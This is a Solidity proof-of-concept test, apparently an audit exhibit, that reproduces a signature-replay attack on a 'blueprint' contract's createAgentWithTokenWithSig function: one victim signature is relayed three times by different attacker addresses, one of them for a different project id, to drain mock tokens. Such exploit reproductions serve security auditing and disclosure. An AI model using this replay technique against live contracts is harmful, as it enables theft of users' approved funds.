// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_366_L03_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);

        _victim(victim);
        _measureToken(address(mockToken));
        _protocol(address(blueprint));

        _fundVictim(victim);

        bytes32 pid = projectId;
        bytes memory sig = _sign(pk, pid, PROPOSAL, SERVER_URL);

        uint256 beforeBal = mockToken.balanceOf(victim);

        _relay(address(0xB0B1), pid, sig);
        _relay(address(0xB0B2), pid, sig);
        _relay(address(0xB0B3), keccak256("different-project"), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 3 * COST, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _relay(address relayer, bytes32 pid, bytes memory sig) private {
        _attacker(relayer);
        vm.prank(relayer);
        try blueprint.createAgentWithTokenWithSig(
            pid, PROPOSAL, address(0), SERVER_URL, address(mockToken), sig
        ) returns (bytes32) {} catch {}
    }
}
